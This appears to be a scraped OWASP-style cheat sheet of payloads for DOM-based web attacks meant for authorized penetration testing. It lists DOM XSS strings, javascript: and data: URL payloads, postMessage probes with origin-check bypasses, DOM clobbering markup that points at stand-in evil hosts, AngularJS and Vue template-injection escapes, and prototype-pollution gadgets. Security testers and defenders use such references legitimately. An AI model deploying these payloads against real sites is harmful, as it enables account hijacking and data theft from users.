# DOM-Based Attacks payloads | OWASP Hunting

Source URL: https://hunting.owasp.org/payloads/dom-based-attacks/
Scraped: 2026-12-24 (OWASP-Hunting commit 35c1f2b, 22 Nov 2026, v1.0.2; 101 payloads). Authorized testing only.

---

Client-side flaws entirely in the browser: JS reads attacker sources (location, document.referrer, window.name, postMessage, storage) and writes to dangerous sinks (innerHTML, eval, location, document.write). Covers DOM XSS source->sink, postMessage abuse, DOM clobbering, client-side template injection (AngularJS/Vue), client-side prototype-pollution gadgets, open-redirect-to-XSS, tabnabbing/window.opener.

## Source probes (place marker, search DOM/JS)
`#dom-marker-hash`, `?dom-marker-query=1`, `window.name='dom-marker-name'`, document.referrer carrying a marker.

## location.hash sink payloads (innerHTML / jQuery selector / document.write)
`#<img src=x onerror=...>`, `#<svg onload=...>`, `#"><img src=x onerror=...>`, `#javascript:...`, `#'-...-'`, `#<script>...</script>`.

## location.search payloads
`?q=<img src=x onerror=...>`, `?q="><svg onload=...>`, `?q=';...;//`, `?q=</script><script>...</script>`, `?q=javascript:...`.

## Navigation sinks (location/href/window.open)
`javascript:...`, `javascript://%0a...`, `data:text/html,<script>...</script>`, `//evil`, `/\\evil`.

## eval / Function / setTimeout string sinks
`';...;'`, `"+...+"`, `` `${...}` ``, `alert\`x\``, `(...)`.

## postMessage sender probes (from a separate origin framing/opening the target)
`<iframe src=TARGET id=t><script>t.onload=()=>t.contentWindow.postMessage('marker','*')</script>`; window.open + setTimeout postMessage; JSON message `{"type":"update","html":"<img src=x onerror=...>"}`; redirect message `{"action":"redirect","url":"javascript:..."}`; prototype-pollution message `{"__proto__":{"polluted":"..."}}`.

## postMessage listener patterns to look for (weak/missing origin checks)
`innerHTML=e.data`; `eval(e.data)`; `e.origin.indexOf('x')!==-1`; `e.origin.endsWith('.x')`; `location=e.data.url`; `e.source.postMessage(secret,'*')`.
Origin-check bypass origins: `https://x.oast.evil`, `https://evilx` (substring), `null` (sandboxed iframe / data: URL).

## DOM clobbering
`<a id=config><a id=config name=url href=//evil/clobber>`; `<form id=x><input name=y></form>`; `<img name=body>`, `<img name=cookie>`, `<img name=getElementById>`; script-loader clobber `<a id=CONFIG><a id=CONFIG name=scriptUrl href=//evil/clobber.js>`; `<iframe name=cfg srcdoc='<a id=url href="//evil/clobber.js">'>`.

## Client-side template injection
AngularJS 1.x: `{{constructor.constructor('...')()}}`, `{{$on.constructor('...')()}}`, charAt/trim sandbox escapes, `<div ng-app ng-csp ng-click=$event.view.document...>`. Vue: `{{_c.constructor('...')()}}`, `{{_Vue.h.constructor('...')()}}`, detect with `{{7*7}}`.

## Client-side prototype pollution (sources + gadgets) - cross-ref prototype-pollution skill
Sources: `?__proto__[polluted]=x`, `?__proto__.polluted=x`, `?constructor[prototype][polluted]=x`, `#__proto__[polluted]=x`, JSON `{"__proto__":{"polluted":"x"}}`. Gadgets to a sink: `?__proto__[src]=data:,...`, `?__proto__[innerHTML]=<img onerror=...>`, `?__proto__[sourceURL]=...`, `?__proto__[href]=javascript:...`, `?__proto__[ALLOWED_ATTR][]=onerror`.

## Other vectors
window.name persistent cross-origin source; document.cookie/localStorage injection into sinks (set on parent/sibling domain); tabnabbing (`target=_blank` no `rel=noopener`; `window.opener.location=...`); open-redirect-to-XSS (`?next=javascript:...`, `?next=%09javascript:`, `?next=java%0ascript:`, `?returnUrl=data:text/html;base64,...`); BroadcastChannel / StorageEvent listeners into sinks; Trusted Types / CSP detection (`require-trusted-types-for 'script'`); `document.domain=`, `location.pathname=//evil`.

## Testing approach
Find sources/sinks with devtools / DOM Invader / static scan of bundled JS. Put a unique marker in each source, search the LIVE DOM and JS traces for where it lands, confirm execution in the real browser (context decides the payload). For postMessage, write a listener-aware page on a separate origin and check event.origin + message-shape validation. Only test accounts you own.

## Common attack vectors / sinks (summary)
Sources: location.hash/search, document.referrer, window.name, postMessage, storage. Sinks: innerHTML, outerHTML, insertAdjacentHTML, document.write, eval, setTimeout(string), new Function, jQuery $()/.html(), location assignment, postMessage with '*'.
